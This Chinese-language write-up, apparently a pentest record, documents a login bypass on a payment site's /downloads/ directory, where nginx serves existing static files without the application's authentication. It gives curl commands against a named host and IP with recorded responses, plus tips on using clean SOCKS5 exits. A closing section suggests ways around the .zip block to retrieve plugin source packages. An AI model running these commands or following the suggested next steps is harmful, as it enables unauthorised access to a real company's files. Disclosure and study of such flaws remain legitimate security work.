# USNpay /downloads/ 已存在静态文件绕过登录门禁匿名读取（nginx 静态直出）

## 原理
`/downloads/` 目录下的请求走 PHP 应用：文件不存在时应用层登录门禁生效，302 跳转 `/member?next=...` 登录页。
但 nginx 对该目录下**真实存在的静态文件**直接静态直出（带 ETag/Last-Modified/Accept-Ranges），完全不经过应用鉴权
⇒ 目录内任何「已存在且后缀未被 URI 级规则拦截」的静态文件都可匿名读取。80 与 443 两个 server 块行为一致。

## 前置条件
- 目标 vhost 需要 `Host: usnpay.com`（直接用 IP 访问默认 404）。
- 无需任何 Cookie / 认证 / 登录态；80 端口本机直连即可（本机有系统代理时务必 `--noproxy '*'`）；
  443 需干净 SOCKS5 出口 + `--resolve usnpay.com:443:177.3.88.140`。
- 文件名需真实存在：从站点页面、前端 bundle、文档链接里收集 `/downloads/` 下的真实文件名。

## 请求 / 命令

### ① 正例：目录内真实存在的静态文件被匿名直出
```bash
curl -sS --noproxy '*' -i -H "Host: usnpay.com" \
  http://177.3.88.140/downloads/USNpay-Integration-Guide.md
```
实测响应：
```
HTTP/1.1 200 OK
Server: nginx
Content-Type: application/octet-stream
Content-Length: 11521
Last-Modified: Sun, 31 May 2026 15:25:56 GMT
ETag: "6a1c5304-2d01"
Accept-Ranges: bytes
```
body 以 `# USNpay 电商对接指南` 开头（魔数 232055534e706179 = "# USNpay"，
sha256=bf7aae20281190534bd7dcbf163614df8b32ea944f65d0c37259b81ffdec8ebb）。
内容为 USNpay 电商对接指南：HMAC-SHA256 请求签名算法、/v1/orders 字段、Webhook 验签方式；
其中密钥均为占位符（pk_live_xxx / sk_live_xxx），无真实凭据，故整体定级 low。

443 复测（经干净出口 SOCKS5）：
```bash
curl -sS -i --resolve usnpay.com:443:177.3.88.140 \
  https://usnpay.com/downloads/USNpay-Integration-Guide.md
# → 同样 200 / 11521B application/octet-stream
```

### ② 对照：目录本应受登录门禁保护（不存在文件 → 302 登录页）
```bash
curl -sS --noproxy '*' -i -H "Host: usnpay.com" \
  http://177.3.88.140/downloads/zz-nonexistent-91357.md
```
实测响应：
```
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=...
Location: /member?next=%2Fdownloads%2Fzz-nonexistent-91357.md
```
⇒ 证明该目录在应用层有登录门禁；能拿到 200 的是 nginx 静态直出路径，绕过了鉴权。

### ③ 唯一屏障：.zip 后缀被 URI 级规则 444 断流（与文件是否存在无关）
```bash
curl -sS --noproxy '*' -i -H "Host: usnpay.com" \
  http://177.3.88.140/downloads/usnpay-for-woocommerce.zip
# 80 : curl (52) Empty reply from server —— 无任何 HTTP 响应 = nginx 444
# 443: curl (56) LibreSSL bad decrypt, code=000 size=0
```
随机不存在的 .zip 同样 444 ⇒ 是 URI 级后缀规则，不是按文件判断；这是源码包取回的唯一屏障。

## 判据（三条同时成立才算数）
1. 已存在静态文件 → 200 + nginx 静态响应头（ETag / Last-Modified / Accept-Ranges，
   Content-Type 常为 application/octet-stream），响应无 Set-Cookie；
2. 同目录随机不存在文件 → 302 `Location: /member?next=...`（证明有登录门禁，
   排除「该目录本来就公开」的假象）；
3. 敏感后缀（.zip 等）→ 444 断流（确认唯一屏障位置，源码包需另找取回路径）。

## 失败时的常见原因
- 直接用 IP 访问 → 404：必须带 `Host: usnpay.com`（vhost 分流）。
- 走了系统代理 → 响应被代理污染/改写：加 `--noproxy '*'` 直连。
- 目标文件不存在 → 302 登录页：本洞只对「目录内已存在且后缀未被拦截」的文件成立，
  需先从页面/bundle 收集真实文件名再验证。
- 443 报 LibreSSL bad decrypt / 握手失败 → 出口被污染或脏 IP，换干净 SOCKS5 出口并用
  `--resolve` 固定解析。
- 拿到 200 但没有 ETag/Last-Modified、带 Set-Cookie → 可能走的是应用层接口而非 nginx 静态直出，
  结论需重新归因。

## 后续利用面
- 本判据是 `/downloads/` 内文件枚举（源码包、文档、备份）的前提：先确认文件存在
  （200 + Content-Length/ETag），再谈取回与内容利用；
- .zip 被 444 拦 ⇒ 取插件源码包需找替代路径：后缀改名镜像、其他目录、应用层下载接口、
  或从前端 bundle 里的真实下载链接入手。